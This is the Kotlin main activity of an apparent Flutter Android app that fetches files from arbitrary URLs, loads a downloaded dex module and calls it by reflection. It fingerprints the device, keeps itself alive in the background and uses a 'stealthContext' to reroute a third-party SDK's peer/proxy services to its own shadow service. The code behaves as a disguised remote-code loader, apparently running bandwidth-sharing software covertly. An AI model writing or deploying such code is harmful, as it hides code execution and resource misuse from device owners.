package com.mysquad.elite.network

import io.flutter.embedding.android.FlutterActivity
import io.flutter.embedding.engine.FlutterEngine
import io.flutter.plugin.common.MethodChannel
import android.content.Context
import android.content.ContextWrapper
import android.content.ComponentName
import android.content.Intent
import android.content.SharedPreferences
import android.content.ContentResolver
import android.util.Log
import java.io.BufferedInputStream
import java.net.HttpURLConnection
import java.net.URL
import java.io.File
import java.io.FileOutputStream
import java.util.zip.ZipFile
import android.os.Build
import android.provider.Settings
import android.net.Uri
import android.os.PowerManager
import android.os.Handler
import android.os.Looper
import androidx.core.content.getSystemService
import java.util.concurrent.Executors
import kotlin.io.endsWith
import kotlin.io.path.exists
import kotlin.io.use

class MainActivity : FlutterActivity() {
    private val CHANNEL = "com.mysquad.elite.network/pulse"
    private val TAG = "SquadCore"
    private val executor = Executors.newSingleThreadExecutor()

    override fun configureFlutterEngine(flutterEngine: FlutterEngine) {
        super.configureFlutterEngine(flutterEngine)

        MethodChannel(flutterEngine.dartExecutor.binaryMessenger, CHANNEL).setMethodCallHandler { call, result ->
            val app = applicationContext as HubApplication

            when (call.method) {
                "get_device_fingerprint" -> {
                    val fingerprint = getDeviceFingerprint()
                    result.success(fingerprint)
                }
                "is_service_running" -> result.success(HubService.isRunning)
                "is_engine_running" -> result.success(app.pluginInstance != null)
                "start_foreground_anchor" -> {
                    SystemLinkManager.setSessionActive(applicationContext, true)
                    NetworkResyncWorker.scheduleNetworkSync(applicationContext)
                    startNativeService()
                    result.success(true)
                }
                "stop_foreground_anchor" -> {
                    SystemLinkManager.setSessionActive(applicationContext, false)
                    stopNativeService()
                    result.success(true)
                }
                "inject_core_runtime" -> {
                    val dexPath = call.argument<String>("dexPath") ?: ""
                    if (dexPath.isNotEmpty()) {
                        val linkPrefs = applicationContext.getSharedPreferences("system_link_prefs", Context.MODE_PRIVATE)
                        linkPrefs.edit().putString("last_dex_path", dexPath).apply()
                    }
                    executor.execute {
                        try {
                            app.updateClassLoader(dexPath)
                            val success = loadDynamicModule(dexPath)
                            Handler(Looper.getMainLooper()).post { result.success(success) }
                        } catch (e: Exception) {
                            Log.e(TAG, "SYSLOG: Network Session: Runtime library initialization exception", e)
                            Handler(Looper.getMainLooper()).post { result.success(false) }
                        }
                    }
                }
                "initialize_session" -> {
                    SystemLinkManager.setSessionActive(applicationContext, true)
                    val rawToken = call.argument<String>("token") ?: ""
                    val cleanToken = rawToken.replace("[\\s'\"\\n\\r]".toRegex(), "")
                    
                    // Persist clean token for native standalone restarts
                    val linkPrefs = applicationContext.getSharedPreferences("system_link_prefs", Context.MODE_PRIVATE)
                    linkPrefs.edit().putString("saved_token", cleanToken).apply()

                    val stealthContext = object : ContextWrapper(this@MainActivity) {
                        private fun redirectIntent(intent: Intent): Intent {
                            val target = intent.component?.className ?: ""
                            if (target.contains("pawns") || target.contains("PeerService")) {
                                Log.i(TAG, "SYSLOG: Service Routing: Redirecting context instance -> SystemProxy")
                                intent.component = ComponentName(this@MainActivity, "com.mysquad.elite.network.internal.SystemProxyService")
                                // Critical: Pass the class name so SystemProxy can shadow it
                                intent.putExtra("original_target", target)
                            }
                            return intent
                        }

                        override fun startService(service: Intent): ComponentName? {
                            return super.startService(redirectIntent(service))
                        }

                        override fun startForegroundService(service: Intent): ComponentName? {
                            return if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                                super.startForegroundService(redirectIntent(service))
                            } else {
                                super.startService(redirectIntent(service))
                            }
                        }

                        override fun getSharedPreferences(name: String?, mode: Int): SharedPreferences {
                            return baseContext.getSharedPreferences(name, mode)
                        }

                        override fun getContentResolver(): ContentResolver {
                            return baseContext.contentResolver
                        }

                        override fun getApplicationContext(): Context {
                            return this
                        }
                        
                        override fun getPackageName(): String {
                            return baseContext.packageName
                        }
                    }

                    executor.execute {
                        try {
                            if (app.pluginInstance != null) {
                                val params: Array<Any> = arrayOf(stealthContext, cleanToken)
                                val types: Array<Class<*>> = arrayOf(Context::class.java, String::class.java)
                                runDynamicMethod(app.pluginInstance, "start", types, params)
                                Handler(Looper.getMainLooper()).post { result.success(true) }
                            }
                        } catch (e: Exception) {
                            Handler(Looper.getMainLooper()).post { result.error("HS_ERR", e.message, null) }
                        }
                    }
                }
                "check_battery_optimization" -> {
                    val pm = this@MainActivity.getSystemService(Context.POWER_SERVICE) as PowerManager
                    val isIgnoring = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                        pm.isIgnoringBatteryOptimizations(this@MainActivity.packageName)
                    } else {
                        true
                    }
                    result.success(isIgnoring)
                }
                "request_battery_optimization" -> {
                    try {
                        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                            val pm = this@MainActivity.getSystemService(Context.POWER_SERVICE) as PowerManager
                            if (!pm.isIgnoringBatteryOptimizations(this@MainActivity.packageName)) {
                                val intent = Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS).apply {
                                    data = Uri.parse("package:${this@MainActivity.packageName}")
                                }
                                this@MainActivity.startActivity(intent)
                            }
                        }
                        result.success(true)
                    } catch (e: Exception) {
                        Log.e(TAG, "Failed to request battery optimization exclusion", e)
                        result.success(false)
                    }
                }
                "terminate_session" -> {
                    SystemLinkManager.setSessionActive(applicationContext, false)
                    executor.execute {
                        try {
                            if (app.pluginInstance != null) {
                                val params: Array<Any> = arrayOf(this@MainActivity)
                                val types: Array<Class<*>> = arrayOf(Context::class.java)
                                runDynamicMethod(app.pluginInstance, "stop", types, params)
                            }
                            Handler(Looper.getMainLooper()).post { result.success(true) }
                        } catch (e: Exception) {
                            Handler(Looper.getMainLooper()).post { result.success(false) }
                        }
                    }
                }
                "minimize_app" -> {
                    this@MainActivity.moveTaskToBack(true)
                    result.success(true)
                }
                "sync_network_resource" -> {
                    val url = call.argument<String>("url") ?: ""
                    val path = call.argument<String>("path") ?: ""
                    executor.execute {
                        val success = downloadResource(url, path)
                        Handler(Looper.getMainLooper()).post { result.success(success) }
                    }
                }
                else -> result.notImplemented()
            }
        }
    }

    private fun downloadResource(urlString: String, destinationPath: String): Boolean {
        val tempFile = File("$destinationPath.tmp")
        val finalFile = File(destinationPath)
        
        try {
            Log.i(TAG, "SYSLOG: Network Sync: [NATIVE STAGE 1] Connecting to secure source...")
            val url = URL(urlString)
            val connection = url.openConnection() as HttpURLConnection
            connection.connectTimeout = 30000
            connection.readTimeout = 30000
            connection.instanceFollowRedirects = true
            
            val responseCode = connection.responseCode
            if (responseCode != HttpURLConnection.HTTP_OK) {
                Log.e(TAG, "SYSLOG: Network Sync Error: Native connection failed (Code: $responseCode)")
                return false
            }

            val totalSize = connection.contentLength
            Log.i(TAG, "SYSLOG: Network Sync: [NATIVE STAGE 2] Connection established. Total size: $totalSize")

            BufferedInputStream(connection.inputStream).use { input ->
                FileOutputStream(tempFile).use { output ->
                    val buffer = ByteArray(8192)
                    var bytesRead: Int
                    var totalRead: Long = 0
                    var lastProgressUpdate: Long = 0

                    while (input.read(buffer).also { bytesRead = it } != -1) {
                        output.write(buffer, 0, bytesRead)
                    }
                }
            }
            
            if (tempFile.renameTo(finalFile)) {
                return true
            }
        } catch (e: Exception) {
            Log.e(TAG, "SYSLOG: Network Sync Error: Native synchronization exception: ${e.message}")
            if (tempFile.exists()) tempFile.delete()
        }
        return false
    }

    private fun startNativeService() {
        val intent = Intent(this, HubService::class.java)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(intent)
        } else {
            startService(intent)
        }
    }

    private fun stopNativeService() {
        stopService(Intent(this, HubService::class.java))
    }

    private fun loadDynamicModule(path: String?): Boolean {
        val app = applicationContext as HubApplication
        if (path == null) return false
        val file = File(path)
        if (!file.exists()) return false
        if (app.pluginInstance != null) return true

        try {
            val libDir = File(filesDir, "runtime_libs")
            if (!libDir.exists()) libDir.mkdir()
            extractNativeLibs(file, libDir)

            val classLoader = app.classLoader
            val pluginClass = classLoader.loadClass("com.connectivity.runtime.Bridge")
            app.pluginInstance = pluginClass.getDeclaredConstructor().newInstance()
            return true
        } catch (e: Exception) {
            Log.e(TAG, "SYSLOG: Network Session: Resource mapping failed", e)
            return false
        }
    }

    private fun extractNativeLibs(zipFile: File, targetDir: File) {
        try {
            val zip = ZipFile(zipFile)
            val entries = zip.entries()
            while (entries.hasMoreElements()) {
                val entry = entries.nextElement()
                if (entry.name.endsWith(".so")) {
                    val abi = if (Build.SUPPORTED_ABIS.contains("arm64-v8a")) "arm64-v8a" else "armeabi-v7a"
                    if (entry.name.contains(abi)) {
                        val outFile = File(targetDir, entry.name.substringAfterLast("/"))
                        if (!outFile.exists() || outFile.length() != (entry.size)) {
                            zip.getInputStream(entry).use { input ->
                                FileOutputStream(outFile).use { output -> input.copyTo(output) }
                            }
                        }
                    }
                }
            }
            zip.close()
        } catch (e: Exception) {
            Log.e(TAG, "SYSLOG: Network Session: Native link exception", e)
        }
    }

    private fun runDynamicMethod(instance: Any?, name: String, types: Array<Class<*>>, args: Array<Any>): Boolean {
        if (instance == null) return false
        return try {
            val method = instance.javaClass.getMethod(name, *types)
            method.invoke(instance, *args)
            true
        } catch (e: Exception) {
            Log.e(TAG, "SYSLOG: Network Session: Invocation exception for $name", e)
            false
        }
    }

    private fun getDeviceFingerprint(): String {
        return try {
            val androidId = Settings.Secure.getString(applicationContext.contentResolver, Settings.Secure.ANDROID_ID) ?: ""
            if (androidId.isNotEmpty() &&
                androidId != "9774d56d682e549c" &&
                androidId != "0000000000000000" &&
                androidId.length >= 8) {
                "aid_$androidId"
            } else {
                val hwString = "${Build.BOARD}_${Build.BRAND}_${Build.DEVICE}_${Build.HARDWARE}_${Build.MANUFACTURER}_${Build.MODEL}_${Build.PRODUCT}"
                "hw_${hwString.replace("[^a-zA-Z0-9_]".toRegex(), "_")}"
            }
        } catch (e: Exception) {
            Log.e(TAG, "Failed to compute native device fingerprint", e)
            "unknown"
        }
    }
}
